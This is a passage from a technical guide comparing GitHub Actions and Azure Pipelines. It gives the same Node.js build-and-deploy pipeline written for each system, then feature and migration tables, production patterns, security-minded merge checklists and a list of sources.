| Inspect variables | `- script: env \| sort` (secrets are not listed). |
| Run a later stage early | Expand the stage and choose **Run stage** (needs the Manage stage run order permission). |
| Stop a stuck run | **Force-cancel** terminates everything immediately; the run is then abandoned and cannot be rerun. |
| Freeze a bad run | **Abandon** makes a failed or canceled run read-only so nobody redeploys its artifact. This cannot be undone. |

Common failures:

| Symptom | Likely cause |
| --- | --- |
| Pipeline does not trigger | `trigger` filters, YAML not on that branch, UI override of triggers, or the pipeline is paused. |
| PR does not trigger (Azure Repos) | No build validation branch policy; the `pr:` block is ignored there. |
| `$(myVar)` printed literally | The variable is undefined at that scope, or was set in a different job without an output variable. |
| `${{ variables.x }}` is empty | The variable is set at run time; template expressions only see compile-time values. |
| Secret is empty in a script | Secrets are not mapped to environment variables automatically; add `env:`. |
| "No hosted parallelism has been purchased or granted" | The organization has no free grant yet; request it or buy a parallel job. |
| Stage waits forever | A pending approval or check on an environment or service connection. |
| "Resource not authorized" | The pipeline has not been permitted to use the service connection, environment, pool or variable group. |
| Stage runs after a failure, or cannot be canceled | A custom `condition` without `succeeded()`. |
| Deployment job has no source code | Deployment jobs do not check out by default; add `- checkout: self`. |
| Job stops at 60 minutes | Default `timeoutInMinutes`, or the free-tier job limit. |

---

# Part 4. Side by side

## 4.1 The same pipeline in both systems

The scenario: a Node.js web app. Every PR is linted, tested and built. Every merge to `main` deploys the same build to staging, then to production after a human approves. Azure access uses federated identity, with no stored cloud secret.

### GitHub Actions

Setup outside the YAML: environments `staging` and `production` (production with required reviewers), each holding variables `AZURE_CLIENT_ID`, `AZURE_TENANT_ID`, `AZURE_SUBSCRIPTION_ID`, `RESOURCE_GROUP` and `APP_NAME`; a federated credential in Entra for each environment.

```yaml
# .github/workflows/build-deploy.yml
name: Build and deploy

on:
  push:
    branches: [main]
  pull_request:
    branches: [main]

permissions:
  contents: read

concurrency:
  group: ${{ github.workflow }}-${{ github.ref }}
  cancel-in-progress: ${{ github.event_name == 'pull_request' }}

jobs:
  build:
    runs-on: ubuntu-latest
    timeout-minutes: 15
    steps:
      - uses: actions/checkout@v7
        with:
          persist-credentials: false

      - uses: actions/setup-node@v7
        with:
          node-version: 24
          cache: npm

      - run: npm ci

      - parallel:
          - run: npm run lint
          - run: npm test

      - run: npm run build

      - name: Package
        run: cd dist && zip -r ../app.zip .

      - uses: actions/upload-artifact@v7
        with:
          name: app
          path: app.zip
          retention-days: 14

  deploy-staging:
    if: github.event_name == 'push'
    needs: build
    runs-on: ubuntu-latest
    environment: staging
    permissions: &deploy-permissions
      id-token: write
      contents: read
    steps: &deploy-steps
      - uses: actions/download-artifact@v8
        with:
          name: app

      - uses: azure/login@<commit-sha>   # pin to a release
        with:
          client-id: ${{ vars.AZURE_CLIENT_ID }}
          tenant-id: ${{ vars.AZURE_TENANT_ID }}
          subscription-id: ${{ vars.AZURE_SUBSCRIPTION_ID }}

      - name: Deploy
        run: |
          az webapp deploy \
            --resource-group "$RESOURCE_GROUP" \
            --name "$APP_NAME" \
            --src-path app.zip \
            --type zip
        env:
          RESOURCE_GROUP: ${{ vars.RESOURCE_GROUP }}
          APP_NAME: ${{ vars.APP_NAME }}

  deploy-production:
    needs: deploy-staging
    runs-on: ubuntu-latest
    environment: production              # pauses for the required reviewers
    permissions: *deploy-permissions
    steps: *deploy-steps                 # same steps; values come from the environment
```

The two deploy jobs share their steps through a YAML anchor, and each reads its own values from its environment's variables. In a larger project, move the deploy job into a reusable workflow and call it once per environment.

### Azure Pipelines

Setup outside the YAML: service connections `sc-staging` and `sc-production` using workload identity federation; environments `staging` and `production` (production with an Approvals check); a build validation branch policy on `main` if the code is in Azure Repos.

```yaml
# azure-pipelines.yml
name: $(Date:yyyyMMdd)$(Rev:.r)

trigger:
  branches:
    include: [main]

pr:                                      # used for GitHub repos; Azure Repos uses branch policy
  branches:
    include: [main]

pool:
  vmImage: ubuntu-latest

variables:
  npm_config_cache: $(Pipeline.Workspace)/.npm

stages:
  - stage: Build
    jobs:
      - job: Build
        timeoutInMinutes: 15
        steps:
          - task: UseNode@1
            inputs:
              version: '24.x'

          - task: Cache@2
            inputs:
              key: 'npm | "$(Agent.OS)" | package-lock.json'
              restoreKeys: |
                npm | "$(Agent.OS)"
              path: $(npm_config_cache)

          - script: npm ci
            displayName: Install
          - script: npm run lint
            displayName: Lint
          - script: npm test
            displayName: Test
          - script: npm run build
            displayName: Build

          - task: ArchiveFiles@2
            inputs:
              rootFolderOrFile: dist
              includeRootFolder: false
              archiveType: zip
              archiveFile: $(Build.ArtifactStagingDirectory)/app.zip

          - publish: $(Build.ArtifactStagingDirectory)/app.zip
            artifact: app

  - stage: DeployStaging
    dependsOn: Build
    condition: and(succeeded(), eq(variables['Build.SourceBranch'], 'refs/heads/main'))
    jobs:
      - deployment: Deploy
        environment: staging
        strategy:
          runOnce:
            deploy:
              steps:
                - task: AzureWebApp@1
                  inputs:
                    azureSubscription: sc-staging
                    appType: webAppLinux
                    appName: my-app-staging
                    package: $(Pipeline.Workspace)/app/app.zip

  - stage: DeployProduction
    dependsOn: DeployStaging
    condition: succeeded()
    isSkippable: false
    jobs:
      - deployment: Deploy
        environment: production          # approval check pauses here
        strategy:
          runOnce:
            deploy:
              steps:
                - task: AzureWebApp@1
                  inputs:
                    azureSubscription: sc-production
                    appType: webAppLinux
                    appName: my-app-prod
                    package: $(Pipeline.Workspace)/app/app.zip
```

The two deployment stages are identical apart from three values. In a real project, move them into a stage template with parameters (`environment`, `serviceConnection`, `appName`).

## 4.2 Feature comparison

| Area | GitHub Actions | Azure Pipelines |
| --- | --- | --- |
| Definition location | `.github/workflows/`, auto-discovered | Any YAML path, registered once per pipeline |
| Hierarchy | Workflow → job → step | Pipeline → stage → job → step |
| Source hosts | GitHub only | Azure Repos, GitHub, Bitbucket, others |
| PR validation | `on: pull_request` | `pr:` (GitHub, Bitbucket) or branch policy (Azure Repos) |
| Manual inputs | `workflow_dispatch` inputs | Runtime `parameters` |
| Stage-level control | Jobs plus `needs`; environments for gates | First-class stages, manual stages, out-of-order stage runs |
| Reuse | Composite actions, reusable workflows, YAML anchors | Templates at step, job, stage and variable level; `extends` |
| Enforced structure | Required workflows via rulesets; allowed-actions policy | `extends` plus Required template check |
| Compile-time logic | Limited (expressions, dynamic matrix) | Rich (`${{ if }}`, `${{ each }}`, typed parameters) |
| Variable syntax | `${{ }}` and shell `$VAR` | `${{ }}`, `$( )`, `$[ ]` |
| Secrets | Org, repo and environment secrets | Secret variables, variable groups, Key Vault links, secure files |
| Cloud auth | OIDC with `id-token: write` | Service connections with workload identity federation |
| Approvals | Environment required reviewers, wait timer, branch rules | Approvals and many checks on environments, service connections and other resources |
| Deployment strategies | Do it yourself in steps | Built-in `runOnce`, `rolling`, `canary` with lifecycle hooks |
| Concurrent steps in a job | `background`, `parallel`, `wait`, `cancel` | Not available; use parallel jobs |
| Matrix | Automatic cross product, `include` / `exclude` | Named entries listed explicitly |
| Test reporting | Step summary or third-party actions | Built-in Tests and Code Coverage tabs |
| Artifacts | `upload-artifact` / `download-artifact` | `publish` / `download`, plus Azure Artifacts feeds |
| Supply-chain controls | SHA pinning, dependency lockfiles, attestations, Dependabot | Task major-version pinning, extension management, required templates |
| Hosted pricing model | Per-minute, free for public repos | Parallel jobs (plus a per-minute GitHub-hosted pool) |
| Local runs | Community tool `act` | No local runner; validate and preview YAML in the editor |
| Ecosystem | Very large public marketplace of actions | Smaller marketplace; strong Azure and enterprise tasks |

Rules of thumb:

- Code on GitHub and a team that wants the lightest setup: GitHub Actions.
- Many environments with formal gates, heavy template standardization, or code in Azure Repos: Azure Pipelines.
- Both are fine for deploying to Azure, AWS, Google Cloud, Kubernetes or on-premises targets.
- They mix well: Azure Pipelines can build GitHub repositories, and GitHub Actions can deploy to anything Azure Pipelines can.

## 4.3 Migrating between them

### Syntax translation

| Azure Pipelines | GitHub Actions |
| --- | --- |
| `trigger: branches: include: [main]` | `on: push: branches: [main]` |
| `pr:` or branch policy | `on: pull_request:` |
| `schedules: - cron:` | `on: schedule: - cron:` |
| `parameters:` | `on: workflow_dispatch: inputs:` |
| `pool: vmImage: ubuntu-latest` | `runs-on: ubuntu-latest` |
| `pool: name: X, demands: [...]` | `runs-on: [self-hosted, ...]` or `group:` |
| `stages:` | Jobs linked by `needs`, or one reusable workflow per stage |
| `dependsOn:` | `needs:` |
| `condition: and(succeeded(), eq(a, b))` | `if: success() && a == b` |
| `- script:` / `- bash:` / `- pwsh:` | `- run:` with `shell:` |
| `- task: Name@1` + `inputs:` | `- uses: owner/action@v1` + `with:` |
| `- checkout: self` (implicit in normal jobs) | `- uses: actions/checkout@v7` (always explicit) |
| `$(myVar)` | `${{ vars.MY_VAR }}`, `${{ env.MY_VAR }}` or `$MY_VAR` |
| `$(Build.SourceBranch)` | `${{ github.ref }}` |
| `$(Build.SourceVersion)` | `${{ github.sha }}` |
| `$(Build.BuildId)` | `${{ github.run_id }}` |
| `$(Build.ArtifactStagingDirectory)` | `${{ runner.temp }}` (no direct equivalent) |
| `##vso[task.setvariable variable=x]v` | `echo "x=v" >> "$GITHUB_ENV"` |
| `##vso[task.setvariable variable=x;isOutput=true]v` | `echo "x=v" >> "$GITHUB_OUTPUT"` |
| `- publish:` / `- download:` | `actions/upload-artifact` / `actions/download-artifact` |
| `Cache@2` | `actions/cache` |
| `- template: steps.yml` | Composite action |
| `- template: jobs.yml` / `extends:` | Reusable workflow |
| Variable group | Organization or environment secrets and variables |
| Service connection (federated) | OIDC login action with `id-token: write` |
| `deployment:` + `environment:` | Job with `environment:` |
| Approval check | Environment required reviewers |

### Practical notes

- **GitHub Actions Importer** (`gh actions-importer`) audits an Azure DevOps organization and generates draft workflows. It handles the mechanical part; expect to rewrite templates, deployment strategies and anything using checks.
- GitHub has no stages. Model each stage as a job (or a reusable workflow) with an `environment`.
- Azure templates with `${{ each }}` loops usually become a matrix or a reusable workflow called several times.
- Azure's built-in test and coverage tabs have no direct equivalent; plan a replacement.
- Move secrets by re-creating them. Neither system lets you export secret values.
- Migrate one pipeline end to end first, run both systems in parallel for a few weeks, then switch branch protection to the new checks.

## 4.4 Production patterns

### Build once, deploy many

Build a single artifact, then promote that exact artifact through every environment. Never rebuild per environment: a rebuild can pick up different dependencies. Keep environment differences in configuration (app settings, variables), not in the build.

### Separate PR validation from release

| Run | Should | Should not |
| --- | --- | --- |
| Pull request | Lint, unit tests, build, security scan; finish in minutes | Use production credentials, deploy to shared environments |
| Merge to main | Everything above, then publish the artifact and deploy to staging | Skip tests because the PR ran them |
| Release | Promote the tested artifact to production behind an approval | Rebuild |

### Version and tag

- Derive the version from a tag or from run metadata (`github.run_number`; Azure `counter()` or `Build.BuildId`).
- Stamp the artifact, the container image tag and the deployment with the same version and the commit SHA.
- For containers, deploy by image digest, not by a mutable tag such as `latest`.

### Monorepos

- Use path filters so each service's pipeline runs only when its folder changes.
- If a required check must always report, keep the trigger broad and decide inside the pipeline: detect changed paths in a first job, output a list, and feed it to a dynamic matrix (GitHub) or to conditions and `each` loops (Azure).
- Share setup through a composite action or a step template so every service builds the same way.

### Control concurrency

- CI: cancel superseded runs (`cancel-in-progress: true`; Azure `pr: autoCancel: true` and `trigger: batch: true`).
- Deployments: never cancel mid-flight. Queue them (GitHub `concurrency` with `queue: max`; Azure Exclusive lock check with `lockBehavior: sequential`).

### Make rollback a first-class path

- Keep previous artifacts long enough to redeploy them.
- The simplest rollback is redeploying the last good version through the same pipeline: a `workflow_dispatch` input or runtime parameter that takes a version.
- Use slots, blue-green or canary where the platform supports them, with an automatic smoke test after routing traffic.

### Keep pipelines fast and cheap

- Cache dependencies; key on the lockfile.
- Split independent work into parallel jobs, or parallel steps on GitHub.
- Set a `timeout-minutes` / `timeoutInMinutes` on every job so a hung process does not burn hours.
- Run on Linux unless you need another OS; macOS and Windows minutes cost more.
- Use shallow clones unless you need history (versioning tools often do; then use `fetch-depth: 0` / `fetchDepth: 0`).
- Reduce artifact retention to what you need.

### Observability

- Fail loudly: notify the team channel on failures of `main` and of deployments, not on every PR.
- Write a short summary per run: version, commit, test totals, deployed URL.
- Track build duration, queue time and failure rate; treat a flaky test as a bug.

## 4.5 Checklists

### Before merging a new GitHub workflow

- [ ] `permissions` is set at the top and is as small as possible.
- [ ] Third-party actions are pinned to a full commit SHA, and the lockfile is current if the repository uses one.
- [ ] No `${{ github.event.* }}` value is interpolated directly into a `run` script.
- [ ] `pull_request_target` and `workflow_run` are absent, or do not execute PR code.
- [ ] Every job has `timeout-minutes`.
- [ ] `concurrency` is set: cancel for CI, queue for deployments.
- [ ] Cloud access uses OIDC, scoped to an environment.
- [ ] Deploy jobs use an `environment` with protection rules.
- [ ] Dependabot is configured for the `github-actions` ecosystem.
- [ ] `.github/workflows/` is covered by `CODEOWNERS`.
- [ ] The workflow passes `actionlint`.

### Before merging a new Azure pipeline

- [ ] Triggers are explicit (`trigger`, `pr` or branch policy, `schedules`).
- [ ] Every custom `condition` includes `succeeded()`.
- [ ] Every job has `timeoutInMinutes`.
- [ ] Deployments use `deployment` jobs targeting an environment with checks.
- [ ] Service connections use workload identity federation and are authorized for this pipeline only.
- [ ] Secrets come from a Key Vault-linked variable group and are mapped with `env:`.
- [ ] Shared logic lives in versioned templates referenced by tag.
- [ ] The pipeline extends the organization's required template, if there is one.
- [ ] Job authorization scope is limited to the current project and referenced repositories.
- [ ] Test results and coverage are published with `succeededOrFailed()`.
- [ ] The compiled YAML has been checked with **Validate**.

---

# Versions used in this guide

Both platforms change often. These were current when the guide was written; check the linked release pages before copying versions into production.

| Item | Version in examples | Status |
| --- | --- | --- |
| `actions/checkout` | v7 | Confirmed in the action's README. |
| `actions/setup-node` | v7 | Seen in the action's README. |
| `actions/upload-artifact` | v7 | Seen in release notes (v7.0.1). |
| `actions/download-artifact` | v8 | Seen in release notes (v8.0.1). |
| `actions/cache` | v5 | Not re-verified; check the releases page. |
| Third-party actions (`azure/login` and others) | `@<commit-sha>` | Pin to the SHA of a release you have reviewed. |
| Azure tasks | Major versions as written (`UseNode@1`, `Cache@2`, `AzureCLI@2`, `AzureWebApp@1`, ...) | `PublishCodeCoverageResults@2` and `UseNode@1` confirmed; others are long-standing majors. |
| Hosted image labels | As listed in 2.8 and 3.8 | `-latest` labels move; the macOS list for Azure was not re-verified. |

# Sources

GitHub Actions

- [Workflow syntax for GitHub Actions](https://docs.github.com/en/actions/reference/workflows-and-actions/workflow-syntax)
- [Expressions](https://docs.github.com/en/actions/reference/workflows-and-actions/expressions)
- [GitHub-hosted runners reference](https://docs.github.com/en/actions/reference/runners/github-hosted-runners)
- [actions/checkout README](https://github.com/actions/checkout)
- [Changelog: Actions steps can now be run in parallel (25 June 2026)](https://github.blog/changelog/2026-06-25-actions-steps-can-now-be-run-in-parallel)
- [Changelog: smarter editing, clearer debugging, and a new case function (29 January 2026)](https://github.blog/changelog/2026-01-29-github-actions-smarter-editing-clearer-debugging-and-a-new-case-function/)
- [Changelog: late March 2026 updates (schedule time zones, environments without deployments)](https://github.blog/changelog/2026-03-19-github-actions-late-march-2026-updates/)
- [Changelog: early September 2026 updates (`vulnerability-alerts` permission)](https://github.blog/changelog/2026-09-03-github-actions-early-september-2026-updates)
- [Changelog: update to GitHub Actions pricing](https://github.blog/changelog/2025-12-16-coming-soon-simpler-pricing-and-a-better-experience-for-github-actions/)
- [InfoQ: GitHub Actions lockfiles reach GA](https://infoq.com/news/2026/11/github-actions-lockfiles-ga)
- [GitHub Actions 2026 security roadmap](https://github.blog/security/supply-chain-security/whats-coming-to-our-github-actions-2026-security-roadmap/)

Azure Pipelines

- [Microsoft-hosted agents](https://learn.microsoft.com/en-us/azure/devops/pipelines/agents/hosted)
- [GitHub-hosted agents with pay-as-you-go pricing are generally available in Azure Pipelines](https://devblogs.microsoft.com/devops/github-hosted-agents-with-pay-as-you-go-pricing-are-now-generally-available-in-azure-pipelines/)
- [Release notes, Sprint 281 (run stages out of order, abandon, force-cancel)](https://learn.microsoft.com/azure/devops/release-notes/2026/sprint-281-update)
- [Release notes, Sprint 275 (Azure DevOps service connection, `AzureCLI@3`)](https://learn.microsoft.com/en-au/azure/devops/release-notes/2026/sprint-275-update)
- [Azure Pipelines task reference](https://learn.microsoft.com/en-us/azure/devops/pipelines/tasks/)
- [PublishCodeCoverageResults@2](https://learn.microsoft.com/azure/devops/pipelines/tasks/test/publish-code-coverage-results)
- [Azure DevOps roadmap](https://learn.microsoft.com/azure/devops/release-notes)
